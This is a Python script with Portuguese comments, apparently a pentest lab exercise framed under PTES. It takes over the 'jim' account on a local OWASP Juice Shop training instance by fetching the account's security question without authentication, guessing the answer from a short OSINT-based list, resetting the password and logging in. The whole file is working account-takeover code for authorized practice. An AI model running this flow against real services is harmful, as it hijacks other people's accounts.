"""
TAREFA 4 - Autenticacao quebrada, Caso 3: Reset Jim's Password
Variante PTES - Password / Authentication Attacks

Estilo PTES: simula uma tentativa realista de ASSUMIR O CONTROLE da conta
jim@juice-sh.op atraves do fluxo de recuperacao de senha, em um unico fluxo
objetivo:
    1. descobrir a rota de recuperacao;
    2. obter a pergunta de seguranca associada a conta (sem autenticacao);
    3. responder a pergunta com um PEQUENO conjunto de respostas plausiveis
       (ataque de dicionario direcionado, baseado em OSINT da identidade);
    4. se a resposta for aceita, redefinir a senha e confirmar a tomada de conta.

Enquadramento: execucao autorizada contra instancia local deliberadamente
vulneravel (OWASP Juice Shop), para medir se a conta PODE ser comprometida por
esse vetor. Ao final, a senha e redefinida para um valor de teste conhecido e o
resultado (comprometida ou nao) e reportado.
"""

import requests

BASE_URL = "http://localhost:3000"
TARGET_EMAIL = "jim@juice-sh.op"
TIMEOUT = 15

SECQ_ENDPOINT = f"{BASE_URL}/rest/user/security-question"
RESET_ENDPOINT = f"{BASE_URL}/rest/user/reset-password"
LOGIN_ENDPOINT = f"{BASE_URL}/rest/user/login"

NOVA_SENHA = "TakenOver123!"

# Pequeno conjunto de respostas plausiveis para "eldest sibling's middle name".
# Jim = referencia a James T. Kirk (Star Trek); seu irmao mais velho e
# George Samuel Kirk -> nome do meio "Samuel". Lista curta estilo PTES.
RESPOSTAS_PLAUSIVEIS = [
    "Samuel", "samuel", "George", "Edward", "James",
    "Tiberius", "Kirk", "David", "Michael", "William",
]


def descobrir_rota():
    print("[1] Descobrindo rota de recuperacao de senha...")
    r = requests.post(RESET_ENDPOINT, json={}, timeout=TIMEOUT)
    print(f"    POST {RESET_ENDPOINT} -> HTTP {r.status_code} (rota confirmada)")
    return RESET_ENDPOINT


def obter_pergunta():
    print("\n[2] Obtendo pergunta de seguranca (sem autenticacao)...")
    r = requests.get(SECQ_ENDPOINT, params={"email": TARGET_EMAIL}, timeout=TIMEOUT)
    try:
        q = (r.json().get("question") or {}).get("question")
    except Exception:
        q = None
    print(f"    GET {SECQ_ENDPOINT}?email={TARGET_EMAIL} -> HTTP {r.status_code}")
    print(f"    Pergunta: \"{q}\"")
    return q


def tentar_respostas():
    print("\n[3] Tentando respostas plausiveis + redefinicao de senha...")
    for i, ans in enumerate(RESPOSTAS_PLAUSIVEIS, 1):
        corpo = {"email": TARGET_EMAIL, "answer": ans,
                 "new": NOVA_SENHA, "repeat": NOVA_SENHA}
        r = requests.post(RESET_ENDPOINT, json=corpo, timeout=TIMEOUT)
        ok = r.status_code == 200
        marca = "[!]" if ok else "   "
        print(f"  {marca} tentativa {i:>2}: answer={ans!r:<12} -> HTTP {r.status_code}"
              f"  '{r.text.strip()[:40]}'")
        if ok:
            print(f"\n    >>> RESPOSTA ACEITA: {ans!r}. Senha redefinida para '{NOVA_SENHA}'.")
            return ans
    return None


def confirmar_takeover():
    print("\n[4] Confirmando tomada de conta: login com a nova senha...")
    r = requests.post(LOGIN_ENDPOINT, json={"email": TARGET_EMAIL, "password": NOVA_SENHA}, timeout=TIMEOUT)
    sucesso = '"token"' in r.text
    print(f"    POST {LOGIN_ENDPOINT} (nova senha) -> HTTP {r.status_code} | "
          f"login {'BEM-SUCEDIDO' if sucesso else 'falhou'}")
    return sucesso


def main():
    print("=" * 78)
    print("TAREFA 4 - PTES Password/Authentication Attacks - Reset Jim (takeover)")
    print(f"Alvo: {TARGET_EMAIL}")
    print("=" * 78)
    descobrir_rota()
    obter_pergunta()
    resposta = tentar_respostas()
    comprometida = confirmar_takeover() if resposta else False

    print("\n" + "=" * 78)
    print("RELATORIO (PTES)")
    print("=" * 78)
    if comprometida:
        print(f"  CONTA COMPROMETIDA: SIM")
        print(f"    - Pergunta obtida sem autenticacao.")
        print(f"    - Resposta adivinhada em dicionario curto: {resposta!r}.")
        print(f"    - Senha redefinida e login confirmado com '{NOVA_SENHA}'.")
        print(f"  Veredito experimental: VERDADEIRO POSITIVO (account takeover).")
    else:
        print(f"  CONTA COMPROMETIDA: NAO (nenhuma resposta do conjunto foi aceita).")
    print("\n  [cleanup] Senha de jim@juice-sh.op deixada como"
          f" '{NOVA_SENHA}' (instancia de teste descartavel; reset total ocorre"
          " ao reiniciar o container).")


if __name__ == "__main__":
    main()
